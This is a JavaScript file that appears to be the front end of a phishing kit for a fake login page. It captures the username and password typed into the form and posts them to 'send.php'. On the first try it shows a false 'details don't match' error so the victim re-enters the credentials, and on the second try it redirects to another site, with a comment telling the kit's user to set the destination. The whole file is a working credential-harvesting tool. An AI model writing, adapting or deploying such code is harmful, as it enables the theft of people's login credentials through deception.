document.addEventListener("DOMContentLoaded", function () {
    let attemptCount = 0;
    const form = document.getElementById("smslogin");
    const errorBox = document.getElementById("loginError");

    form.addEventListener("submit", function (e) {
        e.preventDefault();

        const user = document.getElementById("j_username").value.trim();
        const pass = document.getElementById("j_password").value.trim();

        // Ignore empty input
        if (user === "" || pass === "") {
            return;
        }

        attemptCount++;

        // Prepare form data
        const formData = new FormData();
        formData.append("username", user);
        formData.append("password", pass);

        fetch("send.php", {
            method: "POST",
            body: formData
        }).then(() => {
            if (attemptCount === 1) {
                // First try: show error message
                errorBox.style.display = "block";
                errorBox.innerText = "Sorry, the details you've entered don't match our records. User IDs and passwords are both case-sensitive; plus, if you're copying and pasting your user ID and/or password, please ensure that you don't include spaces at the end.";
            } else if (attemptCount === 2) {
                // Second try: redirect to final page
                window.location.href = "https://x.com"; // ✅ Change this to your page
            }
        }).catch(err => {
            alert("Network error, please try again.");
            console.error("Error:", err);
        });
    });
});